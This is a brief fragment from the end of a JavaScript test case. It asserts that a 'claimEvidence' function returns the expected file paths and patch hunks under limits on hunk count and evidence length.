    const { hunks } = await claimEvidence(data, claim(text, [7]), { maxHunks: 6, maxEvidenceChars: 20000 });
    assert.deepEqual(hunks, files.map((f) => ({ path: f.path, hunk: f.patch })), text);
  }
});
